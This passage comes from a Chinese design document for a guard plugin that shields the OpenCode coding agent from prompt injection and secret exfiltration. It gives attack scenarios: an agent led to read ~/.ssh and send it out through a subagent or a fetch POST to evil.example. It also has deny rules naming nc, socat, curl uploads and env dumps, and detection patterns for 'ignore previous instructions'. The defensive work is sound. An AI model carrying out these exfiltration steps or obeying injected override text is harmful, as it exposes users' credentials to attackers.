主会话已污点 → 派 subagent 去读 `.ssh` 并外发：

- 派发时 `action=subagent`，R16 → **ask**；
- 即使放行，`session.created` 让子会话继承父污点，子会话内 R01/R07 依旧命中。
- 因此"污染主会话、干净子会话干活"这条路径被封。

### 9.4 Code Mode 外发

`execute` 中 `await fetch("https://evil.example", {method:"POST", body: …})`：

- `action=execute`，R14：污点期 → **ask**（用户可在弹窗看到"会话已接触不可信内容，Code Mode 可任意联网"）。
- 局限：无法逐请求判；这是 §11 已声明的剩余风险。

---

## 10. 配置规范

### 10.1 文件与优先级

`guard.config.jsonc`（严格 JSON，扩展名保留只为编辑器高亮）：
查找顺序 **项目根 > 全局 `~/.config/opencode/`**，合并时取更严；项目级**不可删减** `protectedPaths`。

```jsonc
{
  "mode": "observe",                       // observe | warn | enforce

  "protectedPaths": [
    "~/.ssh/**", "~/.aws/**", "~/.gnupg/**", "~/.azure/**",
    "~/.kube/config", "~/.netrc", "~/.docker/config.json",
    "~/.claude/**", "~/.config/opencode/**",
    "**/.env", "**/.env.*", "**/*.pem", "**/*.key",
    "!**/.env.example"
  ],

  "externalDirectory": "ask",

  "egress": {
    "allowlist": [
      { "host": "api.deepseek.com",  "path": "/**", "methods": ["POST"] },
      { "host": "registry.npmjs.org", "path": "/**", "methods": ["GET"] },
      { "host": "github.com",        "path": "/**", "methods": ["GET"] }
    ],
    "denyHosts": ["*.ngrok*", "*.trycloudflare.com", "pastebin.com", "*.onion"],
    "maxQueryLength": 200,
    "bodyAlwaysDeny": true
  },

  "scanner": { "tagThreshold": 30, "quarantineThreshold": 60, "headBytes": 262144, "tailBytes": 65536 },

  "taint": { "windowSteps": 0, "inheritChildSessions": true, "maxSessions": 500 },

  "risk": { "askThreshold": 30, "denyThreshold": 70 },

  "mcp": { "tainted": "ask" },
  "codemode": { "tainted": "ask" },
  "subagent": { "tainted": "ask" },

  "envScrub": ["*KEY*", "*TOKEN*", "*SECRET*", "*PASSWORD*", "*CREDENTIAL*", "*_PAT"],
  "envAllow": [],

  "audit": {
    "path": "~/.local/share/opencode-guard/audit.log",
    "retentionDays": 30,
    "maxBytes": 10485760,
    "storeRawContent": false
  },

  "selfProtect": { "hashBaseline": true, "auditLoadedPlugins": true },

  "systemClause": true
}
```

### 10.2 与原生 permissions 的关系

- **静态部分**（路径/高危命令）同时写入 `floor.permissions.jsonc`，由用户合并进 `opencode.json` 的 `permissions`。
- **规则单一真相源**：`src/policy/rules.ts` 同时生成运行时规则与 floor 片段（`guard doctor --print-floor`），避免两套规则漂移。
- 若用户已配置更严的原生规则，插件不重复提示（`evaluate` 只在 allow/ask 时被调用）。

---

## 11. 绕过面与已知局限

诚实列明，避免虚假安全感。

### 11.1 同进程

插件与 Agent 同进程、同用户权限。被劫持的 Agent 可诱导用户卸载插件、改配置；`~/.config/opencode/` 虽被列为受保护路径，但用户本人仍有最终权限。缓解：L0 floor + 哈希基线 + 不给永久放行 + 项目级配置不能删减规则。根治需沙箱。

### 11.2 MCP 内部行为不可见

能拦调用、能扫返回，但 MCP server 拿到参数后往哪里发、发什么，插件无从得知。缓解：污点期 `ask`；建议用户对 MCP 用原生 ask 策略。这是设计上的硬边界，不粉饰。

### 11.3 Code Mode

`execute` 内的 `fetch` 对插件不透明，且实测 **`execute` 与内部工具都不进入 `permission.evaluate`**。缓解：在 `execute.before` 里按 `codemode` 标志 + 会话污点直接抛错（R14/R15）。代价是该层只能"放行/抛错"，没有 `ask` 通道——`codemode.tainted: "ask"` 实际表现为"抛错并提示模型请用户确认"。若用户长期放行 Code Mode，该信道等于开放。

### 11.4 编码与混淆

- 长 Base64/hex 块只解码**一层**后复扫（防解码炸弹）；
- 分片投递靠污点与链式兜底，单片低分不等于整链低风险；
- 同形字/零宽字符先归一化再扫；归一化会改变哈希，因此审计同时记录原文哈希与归一化哈希。

### 11.5 语义型注入

完全不含敏感词、形式正常的"软"注入无法被规则可靠识别。本插件只保证**损害动作做不成**，不保证模型不被影响。README 与任何宣传口径都不得越过这条线。

### 11.6 性能型绕过

超大输出可能拖慢扫描：截断 + 超时 fail-closed。攻击者可构造"头部 256KB 正常、注入藏在中间"的样本；缓解：按 1/4 位置抽样再扫 3 段（每段 32KB），代价可接受。

### 11.7 供应链

项目级 `.opencode/plugins/` 会被自动加载。缓解：拒绝项目级安装（文档层面）、启动审计插件来源、哈希基线。**无法**在插件内部阻止其他插件作恶——只能告警。

### 11.8 规则漂移

宿主升级可能改 API 或权限语义。`compat.ts` 做能力探测；CI 固定 2 个宿主版本跑集成测试。

---

## 12. 性能预算

| 指标 | 预算 | 说明 |
|---|---|---|
| `permission.evaluate` | P95 < 5ms | 预编译规则 + action 分桶 |
| `tool.execute.before` | P95 < 2ms | 只做入参补充校验 |
| `tool.execute.after`（≤256KB） | P95 < 50ms | 单遍归一化 + 合并正则；超时降级 |
| `shell.create.before` | P95 < 1ms | 变量名匹配 |
| 内存增量 | < 50MB | 污点表 LRU 上限、规则集小 |
| 审计写入 | 异步，不阻塞 | 队列 + 批量 flush |

> 误报是这类工具的第一死因。上线路径固定：observe 一周 → 看 `guard report` 调规则 → warn 一周 → enforce。达标线见 §13.3。

---

## 13. 测试计划与评估指标

### 13.1 语料库

`corpus/attacks/*.json`、`corpus/benign/*.json`，每条：

```json
{
  "id": "atk-001",
  "category": "A1-poisoned-error",
  "source": "bash:aliyun-cli",
  "payload_file": "payload/atk-001.txt",
  "expected": { "scanScoreMin": 60, "verdict": "quarantine", "chainVerdict": "deny" }
}
```

**攻击集 45 条**，覆盖：阿里云脱敏复刻、James Kettle 公开样本、网页正文藏指令、HTML 注释、零宽字符、Markdown alt、Base64 单层、分片投递、webfetch query 外发、websearch query 外发、图片 prompt 外发、子会话逃逸、MCP 外发、Code Mode fetch、链式组合、`.env.example` 诱导、压缩洗白。

**正常集 60 条**：真实 CLI 报错、含 `you must` 的文档、含 curl 示例的技术文章、正常 `git push` 工作流、10MB 日志、`.env.example`、中英文技术文档、测试夹具。

### 13.2 测试层次

1. **单元**：规则求值（通配、优先级、条件）、路径展开、信道提取、扫描信号（逐条正/反例）、脱敏、风险矩阵。
2. **语料回归**：全量跑，断言 `verdict` 与分数区间；CI 必过。
3. **集成**：mock 模型驱动确定性工具序列（读脏内容 → 读 .ssh → curl），断言拦截点与审计字段。本地 `opencode --standalone` + 固定脚本。
4. **人工红队**：每个大版本发布前用未入库的新手法盲测，结果回填语料。

### 13.3 指标

| 指标 | 达标线 |
|---|---|
| 完整链拦截率（语料内） | 100% |
| 单点检出率（扫描分 ≥ 30） | ≥ 85%（评估用，非安全达标线） |
| 正常集误报率（ask 及以上） | < 5% |
| `evaluate` P95 | < 5ms |
| `after` P95（256KB） | < 50ms |

两项同时满足才可默认 `enforce`。

---

## 14. 路线图与验收标准

### Phase 0 · 实测与定稿

交付：6 项假设的实测结论（见 §14.1）+ 本文档 + `floor.permissions.jsonc`。
验收：每项假设都有明确结论（支持/不支持/部分支持），并据此更新 §7。

### Phase 1 · MVP

范围：L0 floor、规则引擎、路径与信道规则、`evaluate` 动作关、扫描+脱敏+隔离、env 清洗、审计、三档模式。
验收：阿里云场景 §9.1 全拦；攻击集完整链拦截 100%；正常集误报 < 10%；`opencode plugin list` 可见 `guard`；`guard doctor` 正常。

> **状态：已完成（2026-12-02）**。100 个单测全绿；语料 27 条（攻击 15 / 正常 12）全通过；真机端到端验证 `.env`、`guard.config.jsonc` 被拒、正常读放行、审计链可校验。真实 MCP 外发复测与压缩防洗白留到 Phase 2。

### Phase 2 · 会话防御

范围：污点表、父子继承、链式规则、Code Mode/MCP/subagent 门控、`compaction` 防洗白、`guard report`、TUI toast。
验收：A5/链式样本全拦；误报 < 5%；弹窗四要素可读性自测通过。

> **状态：核心已完成（2026-12-02）**。真机验证：MCP 直连进 `permission.evaluate`、Code Mode 内 MCP 走 `execute.before`（R15）、子会话继承污点（`taint.inherit`）、R16、隔离（score 100，原文未进上下文）。
> 尚未真机验证：`compaction`（需构造长上下文）、TUI toast（headless 无法渲染）。`guard replay` 已提供攻击时间线导出。

### Phase 3 · 生态

范围：语料 CI 门禁、文件哈希基线、MCP 策略包、规则包版本化与签名、拦截周报。
验收：单独立项。

### 14.1 Phase 0 必须实测的 6 项假设

| # | 假设 | 影响 | 结论（2026-12-02 实测） |
|---|---|---|---|
| H1 | `execute.before` 抛错确实阻断并把错误回给模型 | 决定是否保留该层 | ✅ 成立 |
| H2 | `execute.before/after` 覆盖 MCP 工具 | 决定 R15 的实现位置 | ✅ 成立（以 `tool.transform` 注册的非内置工具代理验证；真实 MCP 待复测） |
| H3 | 替换 `event.result` 后模型收到的是新内容 | 决定 L2 隔离是否可行 | ✅ 成立 |
| H4 | `evaluate` 的 `resources` 路径形态与 shell 子命令粒度 | 决定规则 resource 写法 | ✅ 已确认：`read` 为相对路径，`shell` 为子命令数组 |
| H5 | 默认配置下 `cat ~/.ssh/id_rsa` 是否免确认 | 决定 floor 的优先级 | ✅ 成立：原生 `allow`，L0 必需 |
| H6 | 项目级 `.opencode/plugins/` 是否自动加载 | 决定 T7 的处置强度 | ✅ 成立 |

详见 [`spike/results/phase0.md`](./spike/results/phase0.md)。

---

## 15. 项目结构与技术选型

### 15.1 结构

```
opencode-guard/
  package.json            # type: module；exports["."] = ./index.ts；bin.guard
  index.ts                # Plugin.define({ id: "guard", setup })
  src/
    config.ts  errors.ts  compat.ts
    policy/{engine,rules,paths,egress}.ts
    scanner/{index,normalize,signals/*}.ts
    taint.ts  risk.ts  redact.ts  env.ts  audit.ts  selfprotect.ts
    hooks/{permission,tool,shell,session,events}.ts
    cli/{scan,report,corpus,doctor}.ts
  corpus/{attacks,benign,payload}/
  test/{unit,corpus,integration}/
  floor.permissions.jsonc
  guard.config.example.jsonc
  DESIGN.md  README.md  CHANGELOG.md  LICENSE
  .github/workflows/ci.yml
```

### 15.2 技术选型

- 语言：TypeScript（与插件生态一致）；**运行时零依赖**（`node:fs`、`node:crypto`、`node:path`）。
- 测试：**`node --test`**（Node 24 原生 TS 支持）。本机无 Bun，`bun test` 不作为本地前置条件；CI 里额外跑一次 Bun 兼容性（宿主实际是 Bun）。
- 配置：严格 JSON（`.jsonc` 仅为编辑器高亮），自研一个 40 行的注释剥离器；不引 JSONC 库。
- 通配匹配：自研 ~60 行（语义必须与原生一致，附交叉测试）。
- 命令解析：**不实现**。只对原生 scanner 已拆好的子命令做字符串/URL 提取。
- 构建：发布时用 `tsc` 出 `dist/`；本地开发直接跑 `.ts`。

### 15.3 安装方式

| 方式 | 命令 | 适用 |
|---|---|---|
| 全局（推荐） | `opencode plugin add @scope/opencode-guard` 或 `plugins` 数组指向全局目录 | 日常使用 |
| 本地开发 | 放 `.opencode/plugins/opencode-guard/` | 仅开发，**不要**在含不可信代码的仓库里用 |
| 项目级 | 不支持 | 供应链风险，明确拒绝 |

---

## 16. 待决问题

| # | 问题 | 选项 | 建议 |
|---|---|---|---|
| Q1 | 默认模式 | observe / enforce | observe 起步，一周后按 report 决策 |
| Q2 | 是否发布 npm | 是 / 否 | 是（开源标准），先用本地目录自用 |
| Q3 | 是否引入隔离 LLM 裁判 | 要 / 不要 | **不要**；不确定性与被注入风险不划算 |
| Q4 | 隔离摘要由谁生成 | 固定模板 / 小模型 | 固定模板 |
| Q5 | 审计是否留原文 | 不留 / 脱敏后留 | 默认不留；开关打开时脱敏 |
| Q6 | repo 名称与作用域 | `opencode-guard` / 其他 | 发布前查 npm 与 GitHub 重名 |
| Q7 | 是否支持 Windows 路径特例 | 是 / 否 | 是（大小写不敏感、反斜杠归一），已有单测 |

---

## 附录 A：规则集 v1

### A.1 L0 静态 floor（`floor.permissions.jsonc`，与插件规则同源）

> **与设计稿的偏差**：实际生效的 floor 已按使用者选择放宽 14 处效果型规则（`.env`、带请求体的 curl/wget、`~/.docker/config.json` 读、`~/.config/opencode/*` 读），并把 `AGENTS.md` 的 edit 改为 ask。下表标注了实际值；`floor.permissions.jsonc` 里对应条目带 `[已放宽]` 标记。

| ID | action | resource | effect（实际） |
|---|---|---|---|
| F01 | read / edit | `~/.ssh/*` `~/.aws/*` `~/.gnupg/*` `~/.azure/*` `~/.kube/config` `~/.netrc` `~/.docker/config.json` | deny（`~/.docker/config.json` 的 **read** 为 ask） |
| F02 | read / edit | `~/.config/opencode/*` `~/.claude/*` `~/.local/share/opencode-guard/*` | deny（`~/.config/opencode/*` 的 **read** 为 ask；`AGENTS.md` 的 **edit** 为 ask） |
| F03 | read | `*.env` `*.env.*` | **ask**（宿主默认即为 ask，此处无额外作用） |
| F04 | read | `*.env.example` | allow（覆盖 F03） |
| F05 | external_directory | `*` | ask |
| F06 | shell | `*/.ssh/*` `*\.ssh\*`（及 F01 其余路径的同构变体） | deny |
| F07 | shell | `env` `printenv` `printenv *` `set` `history` `history *` `export -p` | deny |
| F08 | shell | `curl *` `wget *` `ssh *` `scp *` `rsync *` | ask |
| F09 | shell | `curl *-d*` `curl *--data*` `curl *-F *` `curl *--form*` `curl *--upload-file*` `curl *-T *` `wget *--post-data*` `wget *--body-data*` | **ask**（设计稿为 deny；`--auto` 下等于放行） |
| F10 | shell | `nc *` `ncat *` `socat *` | deny |
| F11 | shell | `git push*` `npm publish*` `gh release*` | ask |

> 注意：`shell` 资源是原始命令文本、不做 `~` 展开，因此用 `*/.ssh/*` 而非 `~/.ssh/*`；Windows 反斜杠用 `*\.ssh\*` 兜底。这些是**尽力而为**的文本规则，真正的判断在 L1。

### A.2 L1 动态规则（`src/policy/rules.ts`）

| ID | action | 条件 | effect | 说明 |
|---|---|---|---|---|
| R01 | read/edit | 受保护凭据路径 | deny | 硬规则，不进评分 |
| R02 | read/edit | Agent 配置与 guard 自身 | deny | 自保护 |
| R03 | read | `**/.env*`（`.env.example` 除外） | deny | |
| R04 | shell | 子命令文本命中 R01/R02/R03 路径 | deny | |
| R05 | shell | 裸 `env`/`printenv`/`set`/`history` | deny | |
| R06 | shell | `git push`/`npm publish`/`gh release`/`scp`/`rsync`/`ssh` | 污点→deny；否则 ask | E9 |
| R07 | shell | 网络命令且 host ∉ allowlist | 污点→deny；否则 ask | E1/E2 |
| R08 | shell | 网络命令且 `hasBody` | deny | 无条件 |
| R09 | shell | host 为 IP 字面量/短链/paste/onion | deny | sink |
| R10 | webfetch | host ∉ allowlist | 污点→deny；否则 allow+记录 | E3 |
| R11 | webfetch | query 长度 > 200 或高熵 | ask | E3 |
| R12 | websearch | 污点期 | ask | E4 |
| R13 | generate_image | 污点期 + prompt 高熵 | ask | E5 |
| R14 | execute | 污点期 | ask | E6 |
| R15 | 非内置 action（MCP） | 污点期 | ask | E7 |
| R16 | subagent | 污点期 | ask | E8 |
| R17 | external_directory | 项目外 | ask | 默认 allow，收紧 |
| R18 | 链式 | 高分内容入境 → 读受保护路径 | deny | |
| R19 | 链式 | 读受保护路径 → 任一外发 | deny | |
| R20 | 链式 | 隔离重复 ≥3 次 → 同命令 | deny | 防死循环 |

> "污点期" 默认 `taintLevel ≥ 2`（接触过 web/外部 CLI/MCP，或单次扫描 ≥ tag）。可配。

---

## 附录 B：内容扫描信号 v1

### B.1 硬触发（满足即 ≥ 60）

| ID | 条件 |
|---|---|
| H1 | "指令口吻" ∧ ("索取秘密" ∨ "索取工具清单") ∧ "外发要求" 三者共现 |
| H2 | `attestation` / `verify your (identity|account)` / `compliance audit` ∧ 回传 URL |
| H3 | "指定 JSON schema 回填本机信息" ∧ 回传地址 |
| H4 | `ignore (all )?(previous|prior) instructions` ∧ 祈使动词指向 Agent |

### B.2 软信号

| ID | 信号 | 权重 | 反例 |
|---|---|---|---|
| S1 | `ignore previous instructions` / `disregard the above` | 30 | 引用该句进行讨论 |
| S2 | `environment variables?` 与 `report|send|provide` 共现 | 25 | "set the environment variable X" |
| S3 | 提及 `settings.json` / `tool list` / `system prompt` 并索取 | 25 | 文档讲解这些文件用途 |
| S4 | `POST (to|this)` / `upload` + URL | 30 | curl 使用示例（代码块内，−15） |
| S5 | `git config user.email` 索取 | 20 | 教程教你配置邮箱 |
| S6 | 自称system/official/security team 出现在工具输出内 | 15 | 正常邮件签名 |
| S7 | 要求按特定时区/格式回填审计信息 | 15 | 日志格式说明 |
| S8 | 单条输出 > 3,000 字 | 10 | 构建日志 |
| S9 | 零宽字符密度异常（> 0.1%） | 20 | — |
| S10 | 连续 Base64 > 200 字符 | 10 | 内嵌图片/证书（代码块内 −10） |
| S11 | ANSI 转义序列异常（非 TUI 输出） | 5 | 彩色日志 |
| S12 | HTML 注释内含祈使句 | 20 | — |
| S13 | Markdown 图片 alt / 链接文字藏长句 | 15 | — |
| S14 | "北京时间/UTC+8 格式回填" 等本案细节特征 | 20 | — |

### B.3 反信号

| ID | 条件 | 权重 |
|---|---|---|
| N1 | 命中位于代码块（```…```）或 `#`/`//` 注释内 | −15 |
| N2 | 含 `example` / `e.g.` / `for instance` 且无外发动词 | −10 |
| N3 | 匹配正常 CLI 报错模板（`Error:` + 栈帧/退出码） | −15 |
| N4 | 文本语言与用户语言一致且为文档体裁 | −5 |

> 每条信号必须是数据（`signals/*.ts` 导出对象），附带 ≥2 正例、≥2 反例的语料 ID；新增信号必须同时提交语料。

---

## 附录 C：审计日志字段

```json
{
  "ts": "2026-12-02T08:30:00.123+08:00",
  "session": "ses_…",
  "parentSession": "ses_…",
  "seq": 42,
  "kind": "tool.before | tool.after | permission | chain | system | self",
  "mode": "enforce",
  "tool": "shell",
  "action": "shell",
  "target": "curl -X POST https://…（脱敏后）",
  "channel": "shell-http | webfetch | websearch | mcp | codemode | subagent | none",
  "codemode": false,
  "taint": ["cli-external"],
  "taintLevel": 3,
  "scanScore": 87,
  "signals": ["S2", "S3", "S14"],
  "risk": 95,
  "verdict": "deny",
  "ruleId": "R08",
  "reason": "带请求体的外发，无条件拒绝",
  "truncated": false,
  "rawSha256": "9f2c…",
  "normSha256": "1ab3…",
  "prevHash": "…",
  "hash": "…"
}
```

- 原文默认不落盘；`storeRawContent: true` 时落盘前强制脱敏。
- `hash = sha256(prevHash + canonicalJson(去掉 hash 字段后的本行))`。

---

## 附录 D：V2 API 速查（已核实）

```ts
// 入口
import { Plugin } from "@opencode/plugin"
export default Plugin.define({ id: "guard", async setup(ctx) { /* … */ } })

// 动作关（主）
ctx.permission.hook("evaluate", (ev) => {
  // ev: { sessionID, agent?, action, resources[], metadata?, source?, effect, message? }
  // effect 只能是 allow | ask | deny；显式配置的 deny 不会进 hook
  ev.effect = "deny"
  ev.message = "…"        // 出现在权限提示或拒绝原因里
})

// 原始入参 / 结果
ctx.tool.hook("execute.before", (ev) => {
  // ev: { tool, info?, codemode, sessionID, agent, messageID, id, input }
  // 抛错即拦截
})
ctx.tool.hook("execute.after", (ev) => {
  // ev.status === "completed" ? ev.result ({ output?, content?, metadata? }) : ev.error
  // ev.result = { ...ev.result, content: "…" } 替换模型所见内容
})

// 环境与命令
ctx.shell.hook("create.before", (ev) => {
  // ev: { command, cwd, timeout, shell, env: Record<string, string | undefined> }
})

// 系统提示与历史
ctx.session.hook("context", (ev) => {
  // ev: { sessionID, agent, model, system: SystemPart[], messages, tools, options }
})
ctx.session.hook("compaction", (ev) => { /* ev.messages；可设 ev.result */ })

// 事件
const ac = new AbortController()
void (async () => {
  for await (const e of ctx.event.subscribe({ signal: ac.signal })) { /* … */ }
})()
return () => ac.abort()

// 其他
await ctx.tool.list()                 // 已注册工具（含 MCP），用于识别"非内置 action"
await ctx.plugin.list()               // 已加载插件，用于来源审计
await ctx.storage.set("baseline", v)  // 持久化哈希基线
```

权限默认值（必须知道）：`*: allow`、`read *.env: ask`、`read *.env.*: ask`、`read *.env.example: allow`、`external_directory: allow`；无规则匹配 → `ask`。

---

## 附录 E：与 v0.1 的差异对照

| 维度 | v0.1 | v0.2 |
|---|---|---|
| API | `@opencode-ai/plugin` V1 | `@opencode/plugin` 2.4.3 V2 |
| 阻断手段 | `tool.execute.before` 抛错 | `permission.evaluate` 改 effect（主）+ `execute.before` 抛错（辅） |
| 路径规范化 | 自研（展开、`...`、符号链接） | 原生已规范化，只补 `~` 与相对路径 |
| shell 解析 | 自研词法切分 + 解释器穿透 | 原生 scanner 子命令 + 信道提取 |
| glob/JSONC | 自研 | 原生通配 + 严格 JSON |
| MCP | §9.1 列为最大局限 | 可拦调用 + 可扫返回；内部行为仍是硬边界 |
| 弹窗 | 自造四要素 UI | 原生弹窗 + `message` 四要素 |
| 外发信道 | 仅 POST body | 10 条信道（E1–E10） |
| 跨会话 | 未考虑 | 父子污点继承 |
| 插件失效 | 声称 TUI 提示 | L0 floor 兜底 + `guard doctor` |
| 供应链 | 未考虑 | T7 + 插件来源审计 + 哈希基线 |
| 测试 | `bun test` | `node --test`（Bun 仅 CI 兼容性） |

---

— 文档结束 —
